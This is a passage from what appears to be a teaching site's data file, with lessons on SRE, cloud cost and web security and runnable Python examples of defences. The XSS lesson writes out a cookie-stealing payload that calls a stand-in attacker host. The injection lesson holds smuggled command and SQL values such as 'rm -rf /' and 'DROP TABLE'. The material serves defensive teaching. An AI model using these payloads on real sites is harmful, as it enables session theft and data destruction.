       "user_id": "u_42", "route": "/checkout", "status": 502, "duration_ms": 2310}
print("structured log line:", json.dumps(log))`,run:true}],
q:[{q:"What is distributed tracing and how does context propagate between services?",a:`<p>A trace represents one request; each operation is a span with start time, duration, attributes and a parent span ID. When service A calls B, it sends the trace ID and its span ID in headers (W3C traceparent); B creates child spans with the same trace ID. A backend (Jaeger, Tempo, vendor APM) assembles the tree to show where time went and where errors started.</p>`,
 f:[["Why sample traces, and what's tail-based sampling?","Recording every trace is costly; tail-based sampling decides after the request finishes, keeping all slow or failed traces and a fraction of normal ones."]]}],
fx:{0:[["At night, you get only 40 requests an hour. What is the p99 worth then?","Very little. One percent of 40 is less than one request, so the p99 is just the slowest of them all. One slow request, and the alarm wakes somebody up. So at night, look at a longer time, such as six hours. Or count: the alarm rings only if five requests took over two seconds. And send a test request every minute, to notice an outage even when nobody comes."]]}});

MORE({id:"cloud.sre",
deep:`<p><b>SLI</b> (indicator: e.g. fraction of requests served under 300 ms with non-5xx status), <b>SLO</b> (objective: 99.9% over 30 days), <b>SLA</b> (contract with penalties, looser than the SLO), <b>error budget</b> (1 − SLO: 43 minutes a month at 99.9%). Spend the budget on releases and experiments; when it's exhausted, prioritise reliability. Practices: toil reduction through automation, blameless postmortems, on-call with sustainable load, incident command roles, capacity planning, chaos engineering, and multi-window burn-rate alerts.</p>`,
ex:[{t:"Error budgets and burn-rate alerting",code:R`slo = 0.999
minutes = 30 * 24 * 60
print(f"SLO {slo:.1%}: error budget = {(1 - slo) * minutes:.1f} minutes per 30 days")
for target in (0.99, 0.995, 0.999, 0.9999): print(f"  {target:.2%} -> {(1 - target) * minutes:8.1f} min/month, {(1 - target) * 525_600 / 60:6.2f} h/year")
def burn_rate(error_ratio): return error_ratio / (1 - slo)
for window, err in [("1h", 0.0144), ("6h", 0.006), ("3d", 0.0012)]:
    br = burn_rate(err)
    print(f"last {window}: error ratio {err:.2%} -> burn rate {br:.1f}x  (budget gone in {30 / br:.1f} days)")
print("Google SRE guidance: page at ~14x over 1h (2% of budget), ticket at ~1x over 3 days")`,run:true}],
q:[{q:"What makes a postmortem 'blameless', and why does it matter?",a:`<p>It focuses on how the system and processes allowed the failure (missing safeguards, confusing tools, alert gaps) rather than who made the mistake, assuming people acted reasonably with the information they had. People then share details honestly, which reveals real causes and leads to systemic fixes (automation, guardrails) instead of "be more careful".</p>`,
 f:[["What sections does a good postmortem have?","Summary, impact, timeline, root causes and contributing factors, what went well, and action items with owners and dates."]]}],
fx:{0:[["43 minutes of outage in one piece, or one request in a thousand failing all month: which is worse?","The outage. With even traffic, both use the same share of the budget, but one failure in a thousand is hardly noticed: the app tries again, and it works. In an outage, no second try helps. So set a second goal for a single outage, for example ten minutes at most. And check who gets the small failures: if it's always the same customer, the site is broken for them."]]}});

CON({id:"cloud.cost",d:"cloud",lv:2,after:"cloud.sre",n:"Cloud cost optimisation (FinOps)",
eli5:`The cloud is like a taxi meter that never stops: convenient, but if you leave the engine running you keep paying. FinOps is the habit of watching the meter, switching off what you don't use, and buying in bulk for what you always use.`,
body:`<ul><li><b>Visibility first:</b> tag every resource with owner, team and environment; use cost explorer dashboards and budgets with alerts; show teams their own spend (showback/chargeback).</li>
<li><b>Waste:</b> idle or oversized instances (right-size from utilisation data), unattached volumes and old snapshots, forgotten test environments (schedule them off at night), unused load balancers and IPs.</li>
<li><b>Pricing models:</b> on-demand for spiky or unknown load; savings plans/reserved instances (1–3 year commitments, ~30–70% off) for the steady baseline; spot for interruptible work.</li>
<li><b>Architecture:</b> autoscaling, serverless for spiky low-volume work, storage tiers and lifecycle policies (S3 Infrequent Access, Glacier), caching and CDNs to cut compute and egress, ARM-based instances (Graviton) for better price-performance.</li>
<li><b>Hidden costs:</b> data transfer (egress, cross-AZ, NAT), log ingestion, managed service per-request fees, high-cardinality metrics.</li></ul>
<p>Treat cost as a non-functional requirement: estimate it in design reviews, and track unit economics (cost per request, per customer).</p>`,
keys:["Tag everything; you can't optimise what you can't attribute.","Right-size, turn off idle, commit to the steady baseline, spot the interruptible.","Watch data transfer and logging costs.","Track cost per unit of business value."],
q:[{q:"Your cloud bill doubled last month. How do you investigate?",a:`<p>Break the bill down by service, account, region and tag to find what grew; compare usage metrics (instance hours, GB transferred, requests) with the previous month; look for new resources, runaway autoscaling, a deploy that changed behaviour (chatty cross-AZ calls, debug logging), data transfer spikes, or forgotten experiments. Then fix, add budget alerts and anomaly detection.</p>`,
 f:[["Which line items most often surprise teams?","NAT gateway and inter-AZ data transfer, log ingestion, and idle GPU or database instances."]]},
 {q:"How do you decide how much to commit to with savings plans?",a:`<p>Look at the minimum steady usage over recent months (the baseline that never goes away) and commit to most of it, leaving headroom for architectural changes; cover spikes with on-demand or spot. Review quarterly as usage grows; staggered commitments reduce the risk of over-committing.</p>`,
 f:[["What's the risk of over-committing?","You pay for the commitment even if you migrate, shrink or move to cheaper instance types."]]},
 {q:"How would you reduce the cost of storing years of logs?",a:`<p>Keep recent logs (days to weeks) in the fast, searchable tier; move older logs to object storage in compressed columnar formats (Parquet) with lifecycle rules to infrequent-access and archive tiers; sample or drop noisy debug logs; set retention by log type and compliance needs; query archives on demand with tools like Athena.</p>`,
 f:[["Why compress into columnar formats?","Logs compress very well (10x or more), and columnar files let queries read only the needed fields."]]}],
ex:[{t:"Right-sizing and commitment planning from utilisation data",code:R`fleet = [{"name": "api-1", "vcpu": 8, "cpu_p95": 0.18, "price": 0.34}, {"name": "api-2", "vcpu": 8, "cpu_p95": 0.21, "price": 0.34},
         {"name": "batch", "vcpu": 16, "cpu_p95": 0.85, "price": 0.68}, {"name": "test-env", "vcpu": 4, "cpu_p95": 0.02, "price": 0.17}]
H = 730; savings = 0
for s in fleet:
    if s["cpu_p95"] < 0.05: advice, new = "idle: shut down or schedule off-hours", 0
    elif s["cpu_p95"] < 0.35: advice, new = f"right-size to {s['vcpu'] // 2} vCPU", s["price"] / 2
    else: advice, new = "keep", s["price"]
    saved = (s["price"] - new) * H; savings += saved
    print(f"{s['name']:8} {s['vcpu']:2} vCPU p95 {s['cpu_p95']:.0%} -> {advice:38} saves \x24{saved:7.2f}/mo")
hourly = [12, 12, 13, 12, 18, 25, 30, 28, 22, 15, 13, 12]          # instances in use over a day (sampled)
baseline = min(hourly)
print(f"\ntotal right-sizing savings \x24{savings:.2f}/mo; commit to the baseline of {baseline} instances, cover the peak of {max(hourly)} with on-demand/spot")`,run:true}],
rel:{c:["cloud.aws","cloud.serverless","cloud.vm"]}});

// ---------- Security ----------

MORE({id:"sec.intro",
deep:`<p><b>Core ideas:</b> the CIA triad (confidentiality, integrity, availability); <b>defence in depth</b> (several independent layers); <b>least privilege</b>; <b>secure by default</b>; <b>minimise attack surface</b>; never trust input (validate, encode output, parameterise queries); fail securely; keep secrets out of code; patch dependencies; log and monitor security events; and plan incident response. Security is risk management: likelihood × impact guides priorities.</p>`,
ex:[{t:"Risk scoring: which threats to fix first?",code:R`threats = [("SQL injection in search", 4, 5), ("Leaked AWS keys in a public repo", 3, 5), ("XSS in comments", 3, 3),
           ("DDoS on the marketing site", 2, 2), ("Stolen laptop without disk encryption", 2, 4), ("Weak admin password", 3, 5)]
print(f"{'threat':40} likelihood impact risk")
for name, l, i in sorted(threats, key=lambda t: t[1] * t[2], reverse=True):
    level = "HIGH" if l * i >= 15 else "MED" if l * i >= 8 else "low"
    print(f"{name:40} {l:^10} {i:^6} {l * i:>3} {level}")`,run:true}],
q:[{q:"What does defence in depth look like for a web application?",a:R`<p>Several layers that don't fail together, so one mistake isn't a break-in yet. From outside to inside:</p>
<ul>
<li><b>At the edge:</b> TLS everywhere, a limit on requests, a filter for known attacks (WAF).</li>
<li><b>At the door:</b> login with a second factor, passwords only as slow hashes.</li>
<li><b>In the code:</b> on every request, the server checks whether this user may do this. Queries have parameters, output is encoded, and a content security policy limits the scripts.</li>
<li><b>Behind it:</b> services have only the rights they need, the database can't be reached from the internet, secrets are in a vault, libraries are up to date.</li>
<li><b>If it happens anyway:</b> alerts, and backups that we've tried to restore.</li>
</ul>
<p>To decide where to begin, I ask what is worth stealing, and how somebody would get to it (threat model). And I have it tested, by scanners in every build and by people paid to break in.</p>`,f:[["Which single control gives the biggest win for most companies?","Phishing-resistant MFA (passkeys or security keys) for employees and admins."]]}],
fx:{0:[["You find out that the thief has been inside for three weeks. What changes?","One locked account isn't enough: in three weeks, a thief can build other ways in. So I change every key and password that this admin could reach, and I set up new machines and keep the old ones as evidence. Last week's backup may contain the back door too. And I tell the lawyers today: in the EU, leaked personal data often has to be reported within 72 hours."]]}});

CON({id:"sec.threatmodel",d:"sec",lv:2,after:"sec.intro",n:"Threat modelling with STRIDE",
eli5:`Before building a house you ask: how could a burglar get in? Doors, windows, the garage, a copied key? Threat modelling asks the same about software: what are we protecting, who might attack, how, and what will stop them?`,
body:`<p><b>Four questions:</b> What are we building? What can go wrong? What are we going to do about it? Did we do a good job?</p>
<p><b>Steps:</b> draw a data-flow diagram (users, services, data stores, external systems) and mark <b>trust boundaries</b> (internet → app, app → database, third parties); then walk each element and flow through <b>STRIDE</b>:</p>
<table><tr><th>Threat</th><th>Violates</th><th>Example mitigation</th></tr>
<tr><td><b>S</b>poofing</td><td>Authentication</td><td>MFA, signed tokens, mTLS</td></tr>
<tr><td><b>T</b>ampering</td><td>Integrity</td><td>Signatures, HMAC, input validation, immutable logs</td></tr>
<tr><td><b>R</b>epudiation</td><td>Non-repudiation</td><td>Audit logs with user IDs and timestamps</td></tr>
<tr><td><b>I</b>nformation disclosure</td><td>Confidentiality</td><td>Encryption, access control, minimal data</td></tr>
<tr><td><b>D</b>enial of service</td><td>Availability</td><td>Rate limits, quotas, autoscaling, timeouts</td></tr>
<tr><td><b>E</b>levation of privilege</td><td>Authorisation</td><td>Least privilege, server-side checks, sandboxing</td></tr></table>
<p>Rank threats by risk, record mitigations as tickets, and revisit the model when the design changes. It fits naturally into design docs.</p>`,
keys:["Diagram data flows and trust boundaries first.","STRIDE: spoofing, tampering, repudiation, information disclosure, DoS, elevation of privilege.","Prioritise by risk; turn mitigations into tasks.","Revisit when the design changes."],
q:[{q:"Threat-model a password reset flow.",a:`<p>Spoofing: an attacker requests a reset for a victim (send the link only to the verified email; don't reveal whether the account exists). Tampering: token guessing or modification (long random single-use tokens, stored hashed, expiring in ~15–30 minutes). Information disclosure: tokens leaking via Referer headers or logs (no third-party resources on the reset page, don't log tokens). DoS: email flooding (rate-limit per account and IP). Elevation: reset bypassing MFA (still require MFA after reset; notify the user and revoke other sessions).</p>`,
 f:[["Why store reset tokens hashed?","A database leak would otherwise let attackers reset any pending account."],["What should happen to existing sessions after a reset?","Revoke them, since the reset may be a response to compromise."]]},
 {q:"What is a trust boundary and why does it matter?",a:`<p>A point where data or control passes between components with different levels of trust: browser to server, service to third-party API, user upload to processing worker. Every input crossing a boundary must be authenticated, authorised and validated; many vulnerabilities come from trusting data from the other side (client-side checks, unverified webhooks).</p>`,
 f:[["Is the internal network a trusted zone?","Increasingly not: zero trust treats internal calls as crossing boundaries too."]]},
 {q:"How would you fit threat modelling into a team's normal workflow?",a:`<p>Make it lightweight: a section in design docs for new features touching authentication, payments, personal data or external inputs; a 30–60 minute session with the developers and a security champion; output a short list of threats and mitigations as tickets; revisit at major changes. Reusable checklists for common patterns keep it fast.</p>`,
 f:[["Who should attend?","The engineers building it (who know the design) plus someone with a security mindset; product input helps judge impact."]]}],
ex:[{t:"Generating STRIDE prompts for each element of a data-flow diagram",code:R`elements = {"Browser": "external entity", "API server": "process", "Postgres": "data store",
            "Browser -> API (internet)": "data flow", "Payment provider webhook": "external entity"}
APPLIES = {"external entity": "SR", "process": "STRIDE", "data store": "TRID", "data flow": "TID"}
QUESTIONS = {"S": "Can someone pretend to be this? (authn)", "T": "Can data be modified? (integrity)",
             "R": "Could someone deny an action? (audit logs)", "I": "Could data leak? (confidentiality)",
             "D": "Can it be overwhelmed? (availability)", "E": "Can someone gain extra rights? (authz)"}
for el, kind in elements.items():
    print(f"{el} [{kind}]")
    for letter in APPLIES[kind]: print(f"   {letter}: {QUESTIONS[letter]}")`,run:true}],
rel:{c:["sec.intro","swe.designdoc","sec.authz"]}});

MORE({id:"sec.owasp",
deep:`<p><b>OWASP Top 10, edition of 2025:</b> broken access control (IDOR, missing authorisation checks, and now also SSRF, server-side request forgery), security misconfiguration (default credentials, verbose errors, open buckets), software supply chain failures (outdated or manipulated dependencies, compromised build systems), cryptographic failures (plaintext data, weak algorithms), injection (SQL, commands, LDAP, and XSS), insecure design, authentication failures, software or data integrity failures (unsigned updates, insecure deserialisation), security logging and alerting failures, and mishandling of exceptional conditions (a check that lets people in when it crashes). Broken access control tops the list, as it did in 2021.</p>`,
ex:[{t:"IDOR: the vulnerable handler and the fixed one",code:R`INVOICES = {101: {"owner": "alice", "total": 120}, 102: {"owner": "bob", "total": 90000}}
def get_invoice_vulnerable(current_user, invoice_id):
    return INVOICES.get(invoice_id) or (404, "not found")          # trusts the id in the URL
def get_invoice_fixed(current_user, invoice_id):
    inv = INVOICES.get(invoice_id)
    if inv is None or inv["owner"] != current_user: return 404, "not found"   # don't reveal it exists
    return inv
print("alice requests /invoices/102 (vulnerable):", get_invoice_vulnerable("alice", 102))
print("alice requests /invoices/102 (fixed):     ", get_invoice_fixed("alice", 102))
print("alice requests /invoices/101 (fixed):     ", get_invoice_fixed("alice", 101))`,run:true}],
q:[{q:"What is SSRF and how do you defend against it?",a:R`<p>Server-side request forgery: somebody makes my server open an address of their choice. Typically through a feature such as "show a preview of this link". From outside, nobody can reach the internal services, but my server can. In the cloud, the most valuable target is 169.254.169.254: there, a machine gets its own credentials.</p>
<p>If the feature only needs a few hosts, I allow exactly those. A preview has to open anything, so:</p>
<ul>
<li>Only http and https. I look up the name myself, refuse internal addresses, and connect to exactly the address I've checked.</li>
<li>Every redirect goes through the same check.</li>
<li>Time and size are limited, and no raw error reaches the user.</li>
<li>The program that opens the links runs in a network of its own and can't reach anything internal. On AWS, I also require IMDSv2.</li>
</ul>
<p>The last point counts most: it still helps if I've got the others wrong.</p>`,f:[["Why isn't blocking the string '169.254.169.254' enough?","Attackers use other encodings, DNS names resolving to it, or redirects; validate the resolved IP at connection time."]]}],
fx:{0:[["This hole has been in your live system for a year, and the repair takes ten minutes. What else do you do?","I find out whether somebody has used it. In the access log, I look for accounts that opened many orders that aren't theirs, often one number after the other. If there are any, the lawyers have to know today: in the EU, such a leak often has to be reported within 72 hours. Then I check every other address with an ID in it, because this mistake rarely comes alone."]]}});

MORE({id:"sec.sqli",
deep:`<p><b>Beyond the basics:</b> parameterised queries protect <i>values</i>, not identifiers; for dynamic column names or sort orders, map user input to an allow-list. ORMs parameterise by default but raw query helpers can still be misused (string formatting into text()). Second-order injection: data stored safely is later concatenated into another query. Use least-privilege database accounts (the web app shouldn't be able to DROP tables), and avoid detailed SQL errors in responses. Related: command injection (use subprocess with argument lists, never shell=True with user input), NoSQL injection, and LDAP injection.</p>`,
ex:[{t:"Safe dynamic sorting with an allow-list (parameters can't bind column names)",code:R`import sqlite3
db = sqlite3.connect(":memory:")
db.executescript("CREATE TABLE products(name TEXT, price REAL, rating REAL); INSERT INTO products VALUES ('pen',1.5,4.1),('book',12,4.8),('bag',30,3.9);")
SORTABLE = {"price": "price", "rating": "rating", "name": "name"}
def list_products(sort, direction):
    col = SORTABLE.get(sort)
    if col is None: raise ValueError(f"cannot sort by {sort!r}")
    order = "DESC" if direction == "desc" else "ASC"
    return db.execute(f"SELECT name FROM products ORDER BY {col} {order}").fetchall()   # only allow-listed text
print(list_products("price", "desc"))
for evil in ["price; DROP TABLE products", "(CASE WHEN 1=1 THEN name END)"]:
    try: list_products(evil, "asc")
    except ValueError as e: print("rejected:", e)
import shlex
user_file = "notes.txt; rm -rf /"
print("never: subprocess.run(f'cat {user_file}', shell=True)")
print("safe:  subprocess.run(['cat', user_file]) passes one literal argument:", shlex.join(["cat", user_file]))`,run:true}],
q:[{q:"Is using an ORM enough to prevent SQL injection?",a:`<p>Mostly, for normal query building, because it parameterises values. But raw SQL escape hatches (Django's raw/extra, SQLAlchemy text() with f-strings), dynamic identifiers like column names, and LIKE patterns built by concatenation can still be injectable. Review raw queries, use allow-lists for identifiers, and bind parameters even in raw SQL.</p>`,
 f:[["What's second-order SQL injection?","Malicious input stored safely, then later concatenated into another query by a different code path."]]}],
fx:{0:[["Somebody types <code>'; DROP TABLE users; --</code> into the unsafe version. Is the table gone?","Not with <code>sqlite3</code>: its <code>execute</code> runs only one statement, and reports an error if there are two. But that's luck. Several drivers for PostgreSQL run both. And the attacker doesn't need a second statement: with <code>UNION SELECT</code>, the rows of another table turn up in the result, for example everybody's email address. So even if no table is gone, strangers can read your data."]]}});

MORE({id:"sec.xss",
deep:`<p><b>Types:</b> stored (malicious script saved in the database and shown to others), reflected (in a URL parameter echoed back), DOM-based (client-side JS writes untrusted data into the page via innerHTML, document.write, or eval). <b>Defences:</b> context-aware output encoding (HTML body, attributes, JavaScript, URLs each need different escaping; templating engines and React escape by default), avoid dangerouslySetInnerHTML/innerHTML or sanitise with DOMPurify, a strict <b>Content Security Policy</b> (nonces, no inline scripts), HttpOnly cookies so scripts can't steal sessions, and validating URL schemes (block javascript: links).</p>`,
ex:[{t:"Output encoding by context, and building a Content Security Policy",code:R`import html, json
from urllib.parse import quote
comment = '<img src=x onerror="fetch(\'//evil.example?c=\'+document.cookie)">'
print("raw (dangerous):     ", comment)
print("HTML-escaped:        ", html.escape(comment))
print("inside a JS string:  ", json.dumps(comment).replace("<", "\\u003c"))
print("inside a URL param:  ", quote(comment, safe=""))
link = "javascript:alert(1)"
print("link allowed?", link.split(":")[0].lower() in ("http", "https", "mailto"))
csp = {"default-src": "'self'", "script-src": "'self' 'nonce-r4nd0m'", "object-src": "'none'",
       "base-uri": "'none'", "frame-ancestors": "'none'", "img-src": "'self' https: data:"}
print("Content-Security-Policy:", "; ".join(f"{k} {v}" for k, v in csp.items()))`,run:true}],
q:[{q:"How does a Content Security Policy mitigate XSS even if an injection bug exists?",a:`<p>The browser only executes scripts from sources the policy allows. With script-src 'self' plus nonces and no 'unsafe-inline', injected inline scripts and event handlers don't run, and scripts can't load from attacker domains. It's a second layer: output encoding remains the primary defence.</p>`,
 f:[["Why is 'unsafe-inline' dangerous in script-src?","It allows any inline script, including injected ones, which defeats most of CSP's XSS protection."]]}],
fx:{0:[["All your output is encoded. Now marketing wants a chat window from another company on every page. Is that a risk?","Yes. Its script runs with the same rights as an injected one: it can read what people type, and send requests in their name. And the other company can change it any day, or be hacked itself. So I'd keep it away from the login and the payment page. Elsewhere, I'd put it into an iframe from another domain: then the browser doesn't let it look into my page."]]}});

MORE({id:"sec.csrf",
deep:`<p><b>The attack:</b> the victim is logged in to bank.com (cookie set); they visit evil.com, which auto-submits a form to bank.com/transfer; the browser attaches bank.com's cookies, so the request is authenticated. <b>Defences:</b> SameSite cookies (with Lax, cookies aren't sent on cross-site POSTs; only some browsers use Lax if you say nothing, so always say it), anti-CSRF tokens (synchroniser token tied to the session, or double-submit cookie), checking the Origin/Sec-Fetch-Site headers, requiring re-authentication for sensitive actions, and never changing state on GET requests.</p>`,
ex:[{t:"Synchroniser-token CSRF protection, plus SameSite behaviour",code:R`import secrets, hmac
sessions = {}
def login(user):
    sid = secrets.token_urlsafe(16); sessions[sid] = {"user": user, "csrf": secrets.token_urlsafe(16)}; return sid
def render_form(sid): return f'<input type="hidden" name="csrf" value="{sessions[sid]["csrf"]}">'
def transfer(sid, form, origin):
    s = sessions.get(sid)
    if not s: return "401 not logged in"
    if origin != "https://bank.example": return "403 cross-origin request rejected (Origin check)"
    if not hmac.compare_digest(form.get("csrf", ""), s["csrf"]): return "403 missing or bad CSRF token"
    return f"200 transferred {form['amount']} for {s['user']}"
sid = login("alice")
token = sessions[sid]["csrf"]; print(render_form(sid)[:60] + "...")
print("legit form:   ", transfer(sid, {"amount": 100, "csrf": token}, "https://bank.example"))
print("evil.com form:", transfer(sid, {"amount": 9999}, "https://evil.example"))
print("forged origin, no token:", transfer(sid, {"amount": 9999}, "https://bank.example"))
for same_site in ("Strict", "Lax", "None"):
    sent = {"Strict": False, "Lax": False, "None": True}[same_site]
    print(f"SameSite={same_site:6}: cookie sent on a cross-site POST? {sent}")`,run:true}],
q:[{q:"Some browsers treat cookies as SameSite=Lax by default. Is CSRF solved?",a:`<p>Largely for POST-based attacks, but not entirely. Not every browser has this default, and those that do still send such a cookie with cross-site POSTs for two minutes after it was set. That is why you write SameSite=Lax yourself. Even then Lax sends cookies when a link opens a whole page (so a GET that changes something remains vulnerable), and attacks from a compromised subdomain count as same-site. Keep CSRF tokens or Origin checks for sensitive actions.</p>`,
 f:[["What's the difference between same-site and same-origin?","Same-site compares the registrable domain (a.example.com and b.example.com are same-site); same-origin also requires the same scheme, host and port."]]}],
fx:{0:[["Would you then keep the login of your website in <code>localStorage</code>, and not in a cookie?","Not for a normal website. What my own JavaScript can read, an injected script can read too. It can send the token away, and the attacker uses it on their own computer. A cookie with <code>HttpOnly</code> can't be read, so the script can only act while the page is open. The price: the browser adds this cookie by itself, so I need <code>SameSite</code> and a CSRF token again."]]}});

MORE({id:"sec.authz",
deep:`<p><b>Models:</b> <b>RBAC</b> (roles bundle permissions: admin, editor, viewer; simple, can explode into many roles), <b>ABAC</b> (rules over attributes of user, resource, action and context: "managers can approve expenses under 5,000 in their department during business hours"), <b>ReBAC</b> (relationship-based, Google Zanzibar style: "user is editor of doc via membership of group that owns folder"; tools like OpenFGA, SpiceDB). <b>Enforce</b> on the server for every request, centralise the decision logic (a policy engine like OPA or Cedar), deny by default, filter lists by permission (not just single fetches), and log decisions.</p>`,
ex:[{t:"RBAC and relationship-based checks for documents shared via groups",code:R`ROLE_PERMS = {"viewer": {"read"}, "editor": {"read", "write"}, "owner": {"read", "write", "share", "delete"}}
grants = {("doc:plan", "user:ann"): "owner", ("doc:plan", "group:eng"): "editor", ("folder:hr", "user:hr-lead"): "owner"}
members = {"group:eng": {"user:bo", "user:cy"}}
parents = {"doc:salaries": "folder:hr"}                    # permissions inherit from the folder
def role_of(user, obj):
    best = None
    for subject in [user] + [g for g, ms in members.items() if user in ms]:
        r = grants.get((obj, subject))
        if r and (best is None or len(ROLE_PERMS[r]) > len(ROLE_PERMS[best])): best = r
    if best is None and obj in parents: return role_of(user, parents[obj])
    return best
def can(user, action, obj):
    r = role_of(user, obj); return bool(r and action in ROLE_PERMS[r])
for user, action, obj in [("user:ann", "share", "doc:plan"), ("user:bo", "write", "doc:plan"), ("user:bo", "delete", "doc:plan"),
                          ("user:dee", "read", "doc:plan"), ("user:hr-lead", "read", "doc:salaries"), ("user:bo", "read", "doc:salaries")]:
    print(f"{user:13} {action:6} {obj:13} -> {'ALLOW' if can(user, action, obj) else 'deny'}")`,run:true}],
q:[{q:"How do you avoid leaking unauthorised items in list and search endpoints?",a:`<p>Filter at query time by what the user may see (WHERE owner_id = ? OR document shared with the user's groups), or use a permission service that returns accessible IDs or a query filter; never fetch everything and filter in the UI. Search indexes need permission data too (document ACLs indexed and filtered per query), and counts and facets must respect permissions.</p>`,
 f:[["Why is this harder with ReBAC at scale?","Checking each result individually is slow; systems like Zanzibar offer list-objects queries and pre-computed indexes."]]}],
fx:{0:[["Group A is in group B, and by mistake somebody puts B into A. What does your permission check do?","If it only follows the memberships, it can run in a circle and never come to an end. So it has to remember which groups it has already visited in this check, and skip them. Better still, refuse the change when somebody makes it: two groups that contain each other are nearly always a mistake. I'd also limit the depth, because each level costs another look-up."]]}});

MORE({id:"sec.passwords",
deep:`<p><b>Storage:</b> a slow, salted, memory-hard password hashing function: <b>Argon2id</b> (recommended), scrypt, or bcrypt (72-byte input limit); PBKDF2 with high iterations if FIPS compliance requires it. Salts are unique per password (stored with the hash) and defeat precomputed rainbow tables; a <b>pepper</b> (a secret key kept outside the database) adds protection if only the database leaks. Re-hash on login when parameters are upgraded. <b>Policy (NIST 800-63B):</b> minimum length (15 characters if the password is the only factor, 8 if there is a second one; allow 64 and more), check against breached-password lists, no forced periodic rotation or arbitrary composition rules, rate-limit attempts, support password managers and MFA/passkeys.</p>`,
ex:[{t:"Fast vs slow hashing, salts, and constant-time verification",code:R`import hashlib, hmac, os, time
def pbkdf2(password, salt, iterations):          # PBKDF2-HMAC-SHA256, written out (stdlib: hashlib.pbkdf2_hmac)
    u = hmac.new(password, salt + b"\x00\x00\x00\x01", hashlib.sha256).digest(); out = bytearray(u)
    for _ in range(iterations - 1):
        u = hmac.new(password, u, hashlib.sha256).digest()
        out = bytearray(x ^ y for x, y in zip(out, u))
    return bytes(out)
pw = b"correct horse battery staple"
t = time.perf_counter(); [hashlib.sha256(pw).digest() for _ in range(2_000)]
fast = (time.perf_counter() - t) / 2_000
salt, ITER = os.urandom(16), 2_000          # kept small for the browser; OWASP suggests 600,000+
t = time.perf_counter(); h = pbkdf2(pw, salt, ITER); slow = time.perf_counter() - t
print(f"sha256 once:          {fast * 1e6:8.1f} microseconds per guess -> {1 / fast:,.0f} guesses/s")
print(f"PBKDF2 x{ITER:,}:    {slow * 1000:8.1f} ms per guess           -> {1 / slow:,.0f} guesses/s")
print("(production: Argon2id or scrypt via a library, which also cost memory to defeat GPUs)")
print("same password, different salts:", hashlib.sha256(b"s1" + pw).hexdigest()[:16], hashlib.sha256(b"s2" + pw).hexdigest()[:16])
stored = f"pbkdf2_sha256\x24{ITER}\x24{salt.hex()}\x24{h.hex()}"
def verify(password, stored):
    _, it, s, hh = stored.split("$")
    return hmac.compare_digest(pbkdf2(password, bytes.fromhex(s), int(it)).hex(), hh)
print("stored:", stored[:48] + "...")
print("verify correct:", verify(pw, stored), "| verify wrong:", verify(b"password123", stored))`,run:true}],
q:[{q:"What is credential stuffing and how do you defend against it?",a:`<p>Attackers take username/password pairs leaked from other sites and try them on yours, relying on reuse. Defences: MFA or passkeys, checking passwords against breach corpora at signup and login (Have I Been Pwned's k-anonymity API), rate limiting and bot detection per IP and account, device fingerprinting with step-up challenges, and alerting users about new-device logins.</p>`,
 f:[["Why are generic 'invalid username or password' messages recommended?","They avoid confirming which usernames exist (account enumeration)."]]}],
fx:{0:[["At nine o'clock, 100 people a second log in. One Argon2 hash keeps a core busy for 0.1 seconds and takes 50 MB. What does your server need?","About 10 hashes run at any moment (100 × 0.1). So 10 cores do nothing else, and 500 MB of memory are in use. I'd plan for twice that, because people don't arrive evenly. And I'd let the hashing run on machines of its own: then a rush at the login doesn't slow down everything else."]]}});

MORE({id:"sec.hashing",
deep:`<p><b>Hashing</b> (SHA-256, SHA-3, BLAKE3): one-way fingerprint for integrity and identifiers; no key. <b>MAC</b> (HMAC-SHA256): a keyed hash proving integrity and authenticity between parties sharing a secret (webhooks, API signing, cookies). <b>Symmetric encryption</b> (AES-256-GCM, ChaCha20-Poly1305): confidentiality with a shared key; use authenticated encryption (AEAD) so tampering is detected; never reuse a nonce with the same key. <b>Asymmetric</b>: encryption/key exchange and <b>digital signatures</b> (Ed25519, ECDSA, RSA-PSS) proving who signed, verifiable by anyone with the public key. <b>Encoding</b> (base64, hex) is not encryption. Use well-reviewed libraries; never roll your own crypto.</p>`,
ex:[{t:"Hash vs HMAC vs encoding, and why plain hashes can't authenticate",code:R`import hashlib, hmac, base64
msg = b'{"event": "payment.succeeded", "amount": 4200}'
print("base64 (encoding, reversible):", base64.b64encode(msg)[:40], "->", base64.b64decode(base64.b64encode(msg))[:20])
print("sha256 (fingerprint):", hashlib.sha256(msg).hexdigest()[:32])
print("one changed byte changes everything:", hashlib.sha256(msg.replace(b"4200", b"4201")).hexdigest()[:32])
key = b"whsec_shared_secret"
sig = hmac.new(key, msg, hashlib.sha256).hexdigest()
forged = msg.replace(b"4200", b"1")
print("attacker can recompute a plain hash:", hashlib.sha256(forged).hexdigest()[:16], "(so hashes prove nothing about the sender)")
print("but not the HMAC without the key; verify:", hmac.compare_digest(sig, hmac.new(key, forged, hashlib.sha256).hexdigest()))
print("content-addressed IDs (git, Docker layers) use hashes:", "sha256:" + hashlib.sha256(b"layer bytes").hexdigest()[:12])`,run:true}],
q:[{q:"Why should webhook signature checks use constant-time comparison and a timestamp?",a:`<p>Ordinary string comparison stops at the first differing byte, leaking timing information an attacker could use to guess the signature byte by byte; hmac.compare_digest takes the same time regardless. Including a timestamp in the signed payload and rejecting old requests (e.g. older than 5 minutes) prevents replaying a captured valid webhook.</p>`,
 f:[["What else prevents replay?","Recording processed event IDs and ignoring duplicates (idempotent handling)."]]}],
fx:{0:[["The shared secret has to be changed. How do you do that without losing a single webhook?","For a while, both secrets are valid. Stripe, for example, can keep the old one for some days and sends two signatures, one for each. Meanwhile, I put the new one on my server. If the sender can't do that, my server accepts both for a short time. But if the old one has leaked, I end it at once: refused messages are usually sent again, forged ones do harm."]]}});

MORE({id:"sec.publickey",
deep:`<p><b>Key pairs:</b> what the public key encrypts only the private key decrypts; what the private key signs anyone can verify with the public key. In practice asymmetric crypto is slow, so it's used for key exchange (ECDHE) and signatures, while bulk data uses symmetric ciphers (hybrid encryption). <b>Trust:</b> certificates bind public keys to identities, signed by CAs (PKI); SSH uses trust-on-first-use and known_hosts; PGP used a web of trust. <b>Algorithms:</b> RSA (2048–4096 bits), elliptic curves (X25519 key exchange, Ed25519 signatures: smaller keys, faster), and post-quantum ML-KEM/ML-DSA.</p>`,
ex:[{t:"Toy RSA with small primes: encrypt, decrypt, sign, verify",code:R`p, q = 61, 53                      # real RSA uses primes of ~1024+ bits each
n, phi = p * q, (p - 1) * (q - 1)
e = 17                              # public exponent
d = pow(e, -1, phi)                 # private exponent: inverse of e mod phi
print(f"public key (n={n}, e={e})  private key d={d}")
m = 65
